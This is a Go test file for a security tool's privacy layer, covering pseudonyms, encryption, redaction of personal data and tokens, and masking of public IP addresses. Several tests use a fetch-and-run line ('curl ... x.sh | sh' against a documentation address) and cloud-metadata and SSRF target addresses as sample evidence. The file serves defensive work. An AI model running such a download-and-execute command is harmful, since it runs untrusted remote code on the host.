package core

import (
	"crypto/hmac"
	"crypto/sha256"
	"fmt"
	"math/rand/v2"
	"strings"
	"sync"
	"testing"
)

func TestPrivacy(t *testing.T) {
	a, err := NewPrivacy([]byte("first-test-key-first-test-key-0000"))
	if err != nil {
		t.Fatal(err)
	}
	b, _ := NewPrivacy([]byte("second-test-key-second-test-key-000"))
	p := a.Pseudonym("a", "203.0.113.9")
	if p != a.Pseudonym("a", "203.0.113.9") || p == b.Pseudonym("a", "203.0.113.9") || p == a.Pseudonym("s", "203.0.113.9") || strings.Contains(p, "203") {
		t.Fatal("a pseudonym must be stable, depend on key and kind, and not contain the original")
	}
	sealed := a.Seal("secret evidence")
	if strings.Contains(sealed, "evidence") || sealed == a.Seal("secret evidence") {
		t.Fatal("not encrypted correctly")
	}
	if got, err := a.Open(sealed); err != nil || got != "secret evidence" {
		t.Fatalf("%q %v", got, err)
	}
	if _, err := b.Open(sealed); err == nil {
		t.Fatal("another key can open it")
	}
	if _, err := NewPrivacy([]byte("short")); err == nil {
		t.Fatal("a short key was accepted")
	}
}

// Pseudonyms stand in stored files, so a faster way to make them must not change
// them.
func TestPseudonymsStayTheSame(t *testing.T) {
	secret := []byte("synthetic-secret-synthetic-secret-0000")
	p, err := NewPrivacy(secret)
	if err != nil {
		t.Fatal(err)
	}
	mac := func(key []byte, text string) []byte {
		h := hmac.New(sha256.New, key)
		h.Write([]byte(text))
		return h.Sum(nil)
	}
	key := mac(secret, "tameng/v1/pseudonym")
	var wg sync.WaitGroup
	for g := range 8 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for i := range 500 {
				value := strings.Repeat(fmt.Sprint(g, "-", i), 1+i*7%900)
				if got, want := p.Pseudonym("c", value), fmt.Sprintf("c_%x", mac(key, "c\x00"+value)[:8]); got != want {
					t.Errorf("%d bytes: %s, want %s", len(value), got, want)
					return
				}
			}
		}()
	}
	wg.Wait()
}

// Leaving out patterns that cannot match must not change what is masked.
func TestRedactLeavesNothingOut(t *testing.T) {
	plain := func(s string) string {
		for _, r := range redactions {
			s = r.re.ReplaceAllString(s, r.with)
		}
		return s
	}
	pieces := []string{"0800-0000-1234", "+62 800-0000-123", "62 8", "3201", "0000", "00000000", "a@example.com", "eyJhbGciOi.x", "eyJ", "Bearer abcdefgh1", "basic\tabcdefghij", "bearer ........", "Basic ~~~~====", "pin=123", "otp: 4711",
		"password\"\n:\u00a0abc", "198.51.100.7", "1.1.1.1", "10.0.0.1", strings.Repeat("a", 32), strings.Repeat("f0", 16), strings.Repeat("x_", 20), "00.000.000.0-000.000", "x", "-", ".", "/", " ", "Z", "9", "=", ":", "@", "\u017f", "produk", "order"}
	rnd := rand.New(rand.NewPCG(3, 4))
	masked := make([]int, len(redactions))
	n, least := 60_000, 50 // make race runs with -short, and looks for races
	if testing.Short() {
		n, least = 12_000, 8
	}
	for range n {
		s := ""
		for range 1 + rnd.IntN(5) {
			p := pieces[rnd.IntN(len(pieces))]
			s += p[rnd.IntN(len(p)):]
		}
		if got, want := Redact(s), plain(s); got != want {
			t.Fatalf("%q became %q, want %q", s, got, want)
		}
		for i, r := range redactions {
			if r.re.MatchString(s) {
				masked[i]++
			}
		}
	}
	for i, k := range masked {
		if k < least {
			t.Errorf("only %d samples for %s", k, redactions[i].re)
		}
	}
}

func BenchmarkRedact(b *testing.B) {
	for name, s := range map[string]string{"words": "above 20 requests per second", "count": "tried 1250 different resources, most of them failed", "query": "id=17&name=synthetic", "address": "GET /x from 203.0.113.9 port 40022"} {
		b.Run(name, func(b *testing.B) {
			b.ReportAllocs()
			for b.Loop() {
				Redact(s)
			}
		})
	}
}

func TestRedact(t *testing.T) {
	for _, secret := range []string{"person@example.com", "0000000000000001", "080000001234", "+6280000001234", "0800-0000-1234",
		"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl"} {
		if got := Redact("a=" + secret + " x"); strings.Contains(got, secret) {
			t.Errorf("%s was not masked: %s", secret, got)
		}
	}
}

// A network address is evidence, whoever it belongs to: the server that a payload
// calls back, the target of an SSRF, the address in a forged header. Whoever
// follows up an attack has to see it, in the evidence, in the capture and in the
// text that the AI panel gets.
func TestRedactKeepsAddresses(t *testing.T) {
	for _, s := range []string{"curl http://203.0.113.9/x.sh | sh", "http://169.254.169.254/", "from 2001:db8::7 now", "http://[::1]/ and 10.1.2.3 and 172.16.0.9", "::ffff:198.51.100.7", "ip:2001:db8:1:2:3:4:5:6.", "X-Real-Ip: 198.51.100.77"} {
		if got := Redact(s); got != s {
			t.Errorf("%q became %q, but an address stays", s, got)
		}
	}
	if got := Evidence("curl http://203.0.113.9/x.sh | sh"); got != "curl http://203.0.113.9/x.sh | sh" {
		t.Errorf("the evidence lost the address of the server that the payload calls: %q", got)
	}
	if got := Redact("a=person@example.com from 203.0.113.9"); strings.Contains(got, "person@") || !strings.Contains(got, "203.0.113.9") {
		t.Errorf("the e-mail address must go and the address must stay: %q", got)
	}
}

// What leaves the machine has no public address. Private, loopback, link-local
// and metadata addresses are the aim of an attack and stay, and so does text that
// only looks like an address.
func TestMaskAddresses(t *testing.T) {
	for _, s := range []string{"curl http://203.0.113.9/x.sh | sh", "from 2001:db8::7 now", "ip:2001:db8:1:2:3:4:5:6.", "x=[2001:db8::1]:8080", "::ffff:198.51.100.7", "a 2001:db8:: b", "2001:DB8::A", "http://172.32.0.1/"} {
		if got := MaskAddresses(s); !strings.Contains(got, "[IP]") || strings.Contains(strings.ToLower(got), "db8") || strings.Contains(got, ".9/") || strings.Contains(got, "198.51") || strings.Contains(got, "172.32") {
			t.Errorf("%q became %q, an address is left", s, got)
		}
	}
	for _, s := range []string{"http://[::1]/", "http://[fd00:ec2::254]/", "fe80::1 is near", "::ffff:169.254.169.254", "10.1.2.3", "172.16.0.9", "172.31.255.1", "192.168.1.1", "127.0.0.1", "100.100.100.200", "0.0.0.0",
		"at 12:30:45.123", "mac de:ad:be:ef:00:11", "std::string and a::b::c", "::", "see 12:30: done", "no address in this text"} {
		if got := MaskAddresses(s); got != s {
			t.Errorf("%q became %q, but nothing in it is an address that reveals somebody", s, got)
		}
	}
	if got := MaskAddresses("curl http://203.0.113.9/x.sh | sh"); got != "curl http://[IP]/x.sh | sh" {
		t.Errorf("%q", got)
	}
}

func TestCatalogIsConsistent(t *testing.T) {
	seen := map[string]bool{}
	for _, m := range Catalog() {
		if seen[m.ID] || m.Name == "" || m.Severity < 1 || m.Severity > 10 || m.Attacker == "" || m.Defence == "" || m.Fix == "" {
			t.Errorf("%s is incomplete or duplicated", m.ID)
		}
		seen[m.ID] = true
		if m.Status != "covered" && m.Status != "partial" && m.Status != "outside" {
			t.Errorf("%s: status %q", m.ID, m.Status)
		}
	}
	if len(seen) < 40 {
		t.Fatalf("only %d methods", len(seen))
	}
}
